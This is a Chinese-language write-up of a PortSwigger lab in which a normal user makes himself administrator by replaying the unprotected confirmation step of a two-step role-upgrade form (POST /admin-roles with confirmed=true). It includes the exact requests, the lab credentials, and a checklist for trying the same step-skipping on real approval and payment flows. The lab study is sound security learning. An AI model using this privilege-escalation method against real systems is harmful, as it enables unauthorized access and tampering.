# Mystery Lab 06：多步流程单步鉴权缺失（Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger Web Security Academy · Mystery challenge |
| 实例 | `0a38005f03a211d080390dfc000f00d9.web-security-academy.net` |
| 目标 | 普通用户把自己提成管理员 |
| 结果 | **Solved**（面板 `wiener (ADMIN)`，页面 `Congratulations`） |
| 手法 | 跳过第一步，直接打无鉴权的「确认」步：`POST /admin-roles` + `confirmed=true` |

## 一、先把管理员的流程走一遍

`administrator:admin` 登入后台，`/admin` 只有一张表单：

```html
<form action='/admin-roles' method='POST'>
  <select name='username'> carlos / administrator / wiener </select>
  <button name='action' value='upgrade'>Upgrade user</button>
</form>
```

第一步提交后**不是重定向**，而是同一个 URL 直接渲染确认页：

```
POST /admin-roles   username=carlos&action=upgrade
→ 200  确认页（仍是 /admin-roles）

<form action="/admin-roles" method="POST">
  <input type="hidden" name="action"    value="upgrade">
  <input type="hidden" name="confirmed" value="true">
  <input type="hidden" name="username"  value="carlos">
  <button type="submit">Yes</button>
</form>
```

所以这个流程是「两步、同一个端点」：`confirmed=true` 就是第二步的开关。

## 二、以普通用户直接走第二步

```
登录 wiener:peter

GET  /admin                                          → 401
POST /admin-roles  username=wiener&action=upgrade    → 401 "Unauthorized"   ← 第一步有校验
POST /admin-roles  action=upgrade&confirmed=true&username=wiener
                                                     → 302 /admin            ← 第二步没有
GET  /admin                                          → 200，面板 wiener (ADMIN)
```

首页 → `Solved`。

## 三、判据矩阵

| 请求 | 身份 | 结果 |
|---|---|---|
| `GET /admin` | wiener（普通） | 401 |
| `POST /admin-roles`（无 `confirmed`） | wiener（普通） | 401 `Unauthorized` |
| `POST /admin-roles` + `confirmed=true` | wiener（普通） | **302 `/admin`** |
| `GET /admin`（提权后） | wiener（ADMIN） | **200**，`wiener (ADMIN)` |

## 四、为什么成立

| 环节 | 机制 |
|---|---|
| 鉴权位置 | 只校验第一步（进入确认页的那个请求） |
| 状态机实现 | 两步共用 `POST /admin-roles`，靠隐藏字段 `confirmed=true` 区分阶段 |
| 结果 | 第二步信任客户端提交的「我已确认」，任何人都能直接构造该请求，越过第一步的鉴权 |

这类设计的通病：把「流程走到哪一步」编码在客户端可控字段里（`confirmed`、`step=2`、`stage`、`verified`），而鉴权只挂在入口。

## 五、可迁移到真实目标

```
① 用高权/管理员账号把敏感流程完整走一遍，逐跳记录请求（不要只看第一个请求）
② 找到「真正落地副作用」的那一跳：删/改/授权/发布 的最终请求
③ 用低权账号直接重放那一跳，带上它需要的全部字段（尤其隐藏字段）
④ 若失败，按顺序试：去掉前置步骤的 token / 伪造 step 标志 / 保留 confirmed 类字段 / 换动词
⑤ 判定：状态码变化 + 目标对象状态真实变化（列表里出现 ADMIN）
```

真实环境里常见于：**审批流**（提交 → 复核 → 生效）、**支付确认**（下单 → 确认 → 扣款）、**工单流转**（创建 → 派单 → 关闭）。前端把"第几步"写进隐藏域或 `localStorage` 的，基本都能直接跳步。

## 六、教训

1. **确认页不等于重定向**。第一次脚本假设第一步会 302，结果 200 且没打印正文，差点漏掉整个确认表单 —— 多步流程里每一步都要看 body，不只看 Location。
2. **两步可能共用一个端点**。`/admin-roles` 既是第一步也是第二步，只按 URL 去重会把它当成一个接口，从而漏掉 `confirmed` 这个开关。
3. **参数名要从页面抄，不要猜**。`action`、`confirmed`、`username` 三个隐藏域都是从确认页 HTML 里直接读出来的；自己猜 `confirm=1` 只会得到 401。
4. **401 出现在第一步，不代表第二步也被保护**。这正是本 lab 的全部内容：鉴权覆盖了入口，没覆盖状态机的终态。
